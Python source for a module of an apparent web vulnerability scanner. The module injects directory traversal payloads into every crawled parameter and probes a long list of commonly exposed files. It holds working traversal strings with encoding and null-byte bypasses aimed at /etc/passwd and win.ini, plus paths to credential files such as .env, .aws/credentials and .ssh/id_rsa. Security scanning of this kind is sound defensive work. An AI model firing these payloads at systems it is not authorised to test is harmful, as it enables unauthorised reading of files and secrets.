"""
Wardyn - Directory Traversal Scanner

Detects path traversal vulnerabilities by injecting traversal sequences
and checking for OS file content indicators in responses.

Detection approach:
- Injects classic ../ sequences targeting known OS files
- Checks response for file content markers (e.g., root:x: for /etc/passwd)
- Tests both GET parameters and form fields
- Also checks for common exposed paths (/.env, /config, etc.)
"""

from __future__ import annotations

import httpx
from loguru import logger

from backend.config import Severity
from backend.models import Vulnerability
from backend.scanner.base import BaseScanner

TRAVERSAL_PAYLOADS = [
    # Linux — classic
    ("../../../etc/passwd", "root:"),
    ("../../../../etc/passwd", "root:"),
    ("../../../../../etc/passwd", "root:"),
    # Linux — dot-dot tricks
    ("....//....//....//etc/passwd", "root:"),
    ("..././..././..././etc/passwd", "root:"),
    # Linux — URL-encoded
    ("..%2f..%2f..%2fetc%2fpasswd", "root:"),
    ("..%252f..%252f..%252fetc%252fpasswd", "root:"),
    ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "root:"),
    # Linux — Unicode bypass
    ("..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", "root:"),
    ("..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd", "root:"),
    # Linux — backslash on Linux (sometimes works)
    ("....\\....\\....\\etc\\passwd", "root:"),
    # Linux — absolute
    ("/etc/passwd", "root:"),
    ("/proc/self/environ", "HOME="),
    # Windows — backslash
    ("..\\..\\..\\windows\\win.ini", "[fonts]"),
    ("..%5c..%5c..%5cwindows%5cwin.ini", "[fonts]"),
    ("../../../windows/win.ini", "[fonts]"),
    # Null byte (legacy PHP/older systems)
    ("../../../etc/passwd%00.html", "root:"),
    ("../../../etc/passwd%00.jpg", "root:"),
]

EXPOSED_PATHS = [
    # Environment & secrets
    (
        "/.env",
        ["DB_PASSWORD", "DB_HOST", "SECRET_KEY", "API_KEY", "APP_KEY", "DATABASE_URL"],
    ),
    ("/.env.local", ["DB_PASSWORD", "SECRET_KEY", "API_KEY"]),
    ("/.env.production", ["DB_PASSWORD", "SECRET_KEY"]),
    ("/.env.backup", ["DB_PASSWORD", "SECRET_KEY"]),
    # Git / version control
    ("/.git/HEAD", ["ref: refs/"]),
    ("/.git/config", ["[core]", "[remote"]),
    ("/.git/COMMIT_EDITMSG", []),
    ("/.svn/entries", ["svn"]),
    # WordPress
    ("/wp-config.php.bak", ["DB_NAME", "DB_PASSWORD"]),
    ("/wp-config.php~", ["DB_NAME", "DB_PASSWORD"]),
    # Config backups
    ("/config.php.bak", ["password", "db_pass"]),
    ("/config.yml", ["password", "secret", "key"]),
    ("/config.yaml", ["password", "secret", "key"]),
    ("/application.yml", ["password", "secret"]),
    ("/application.properties", ["password", "datasource"]),
    ("/settings.py", ["SECRET_KEY", "DATABASE"]),
    # Cloud credentials
    ("/.aws/credentials", ["aws_access_key_id", "aws_secret_access_key"]),
    ("/.docker/config.json", ["auth", "auths"]),
    ("/.kube/config", ["apiVersion", "clusters"]),
    ("/.ssh/id_rsa", ["BEGIN"]),
    ("/.ssh/id_ecdsa", ["BEGIN"]),
    # Web server info
    ("/server-status", ["Apache Server Status"]),
    ("/server-info", ["Apache Server Information"]),
    ("/phpinfo.php", ["phpinfo()", "PHP Version"]),
    ("/.htaccess", ["RewriteEngine", "AuthType"]),
    ("/web.config", ["<configuration"]),
    # Dependency manifests (info disclosure)
    ("/composer.json", ["require"]),
    ("/package.json", ["dependencies", "scripts"]),
    ("/requirements.txt", ["django", "flask", "fastapi"]),
    ("/Gemfile", ["gem ", "ruby"]),
    ("/pom.xml", ["<groupId>", "<artifactId>"]),
    ("/build.gradle", ["dependencies", "plugins"]),
    # CI/CD
    ("/.travis.yml", ["language:", "script:"]),
    ("/Dockerfile", ["FROM ", "RUN "]),
    ("/docker-compose.yml", ["services:", "image:"]),
    ("/docker-compose.yaml", ["services:", "image:"]),
    # Log files
    ("/debug.log", ["error", "warning", "exception"]),
    ("/error_log", ["error", "warning"]),
    ("/access.log", ["GET ", "POST "]),
    # SQL dumps
    ("/backup.sql", ["INSERT INTO", "CREATE TABLE"]),
    ("/dump.sql", ["INSERT INTO", "CREATE TABLE"]),
    ("/db.sql", ["INSERT INTO", "CREATE TABLE"]),
    # Robots / sitemap
    ("/robots.txt", ["Disallow"]),
    ("/sitemap.xml", ["<urlset", "<sitemapindex"]),
    ("/.well-known/security.txt", ["Contact:"]),
    # Admin interfaces
    ("/admin/", []),
    ("/administrator/", []),
    ("/debug/", []),
    ("/console/", []),
    ("/actuator/", ["status", "health"]),  # Spring Boot
    ("/actuator/env", ["activeProfiles"]),  # Spring Boot env dump
    ("/actuator/health", ["status"]),
    ("/__debug__/", []),  # Django debug toolbar
    ("/_profiler/", []),  # Symfony profiler
]


class TraversalScanner(BaseScanner):
    name = "traversal"
    description = "Directory Traversal and Exposed Files Scanner"

    async def _test_param_traversal(
        self,
        client: httpx.AsyncClient,
        url: str,
        param: str,
        method: str = "GET",
    ) -> None:
        """Test a parameter for path traversal."""
        for payload, marker in TRAVERSAL_PAYLOADS:
            if method == "GET":
                resp = await self._request(client, "GET", url, params={param: payload})
            else:
                resp = await self._request(client, "POST", url, data={param: payload})

            if resp is None:
                continue

            if marker and marker in resp.text:
                self._add_finding(
                    Vulnerability(
                        name=(
                            f"Directory Traversal via {method} " f"parameter '{param}'"
                        ),
                        category="Directory Traversal",
                        severity=Severity.CRITICAL,
                        url=url,
                        method=method,
                        parameter=param,
                        payload=payload,
                        evidence=self._snippet(resp.text, 300),
                        description=(
                            f"The parameter '{param}' is vulnerable to directory "
                            f"traversal. The payload '{payload}' retrieved system "
                            f"file contents (marker: '{marker}' found in response)."
                        ),
                        impact=(
                            "An attacker can read arbitrary files from the server, "
                            "including configuration files with credentials, "
                            "source code, and other sensitive data."
                        ),
                        recommendation=(
                            "1. Never use user input directly in file paths.\n"
                            "2. Use an allowlist of permitted files/directories.\n"
                            "3. Canonicalize paths and verify they stay within "
                            "the intended directory.\n"
                            "4. Run the application with minimal filesystem "
                            "permissions."
                        ),
                        confidence="high",
                        raw_response_snippet=self._snippet(resp.text),
                    )
                )
                return

    async def _check_exposed_paths(self, client: httpx.AsyncClient) -> None:
        """Check for commonly exposed sensitive files and directories.

        Runs all path checks concurrently (up to 6 at a time) so that a slow
        or unreachable host doesn't block the full list sequentially.
        """
        import asyncio
        from urllib.parse import urljoin

        base = self.crawl_result.target_url.rstrip("/")
        sem = asyncio.Semaphore(6)

        async def _check_one(path: str, markers: list) -> None:
            async with sem:
                if self._host_unreachable:
                    return
                url = urljoin(base + "/", path.lstrip("/"))
                resp = await self._request(client, "GET", url)

                if resp is None or resp.status_code in (404, 403, 401, 405):
                    return

                if resp.status_code == 200:
                    if not markers:
                        if len(resp.text) > 100:
                            self._add_finding(
                                Vulnerability(
                                    name=f"Exposed Path: {path}",
                                    category="Sensitive Data Exposure",
                                    severity=Severity.MEDIUM,
                                    url=url,
                                    evidence=f"HTTP {resp.status_code}, body length: {len(resp.text)}",
                                    description=(
                                        f"The path {path} is accessible and returned "
                                        f"a response with {len(resp.text)} bytes."
                                    ),
                                    impact="Sensitive functionality or data may be exposed.",
                                    recommendation=f"Restrict access to {path} or remove it from production.",
                                    confidence="medium",
                                )
                            )
                        return

                    for marker in markers:
                        if marker in resp.text:
                            severity = Severity.CRITICAL
                            if path in (
                                "/robots.txt",
                                "/sitemap.xml",
                                "/.well-known/security.txt",
                            ):
                                severity = Severity.INFO

                            self._add_finding(
                                Vulnerability(
                                    name=f"Sensitive File Exposed: {path}",
                                    category="Sensitive Data Exposure",
                                    severity=severity,
                                    url=url,
                                    evidence=f"Marker found: '{marker}'",
                                    description=(
                                        f"The file {path} is publicly accessible and "
                                        f"contains sensitive content (matched: '{marker}')."
                                    ),
                                    impact=(
                                        "Exposed configuration files, backups, or source "
                                        "control metadata can reveal credentials, internal "
                                        "architecture, and other sensitive information."
                                    ),
                                    recommendation=(
                                        f"1. Remove {path} from the web root.\n"
                                        f"2. Block access via web server configuration.\n"
                                        f"3. Review exposed data for credential leaks."
                                    ),
                                    confidence="high",
                                    raw_response_snippet=self._snippet(resp.text, 300),
                                )
                            )
                            break

        await asyncio.gather(
            *[_check_one(path, markers) for path, markers in EXPOSED_PATHS],
            return_exceptions=True,
        )

    async def scan(self) -> list[Vulnerability]:
        logger.info(
            f"[{self.name}] Starting directory traversal scan (mode={self.mode})..."
        )

        tested: set[str] = set()

        async with self._build_client() as client:
            # Exposed path checks are passive — always run in every mode
            await self._check_exposed_paths(client)

            if not self._mode_allows("inject_payloads"):
                logger.info(
                    f"[{self.name}] Safe mode — skipping traversal payload injection"
                )
            else:
                # Test ALL GET parameters for traversal
                for endpoint in self.crawl_result.endpoints:
                    for param in endpoint.params:
                        key = f"{endpoint.url}|{param}|GET"
                        if key in tested:
                            continue
                        tested.add(key)
                        logger.debug(
                            f"[{self.name}] Testing GET param '{param}' on {endpoint.url}"
                        )
                        await self._test_param_traversal(
                            client, endpoint.url, param, "GET"
                        )

                # Test ALL form fields (not just path-named ones — real-world
                # traversal hides behind generic param names like 'id', 'cat', 'lang')
                for form in self.crawl_result.forms:
                    for field in form.fields:
                        if field.field_type in ("submit", "button", "password", "file"):
                            continue
                        key = f"{form.action}|{field.name}|{form.method}"
                        if key in tested:
                            continue
                        tested.add(key)
                        await self._test_param_traversal(
                            client, form.action, field.name, form.method
                        )

        logger.info(
            f"[{self.name}] Complete — {len(self.findings)} findings, "
            f"{len(tested)} params tested"
        )
        self._log_scan_summary()
        return self.findings
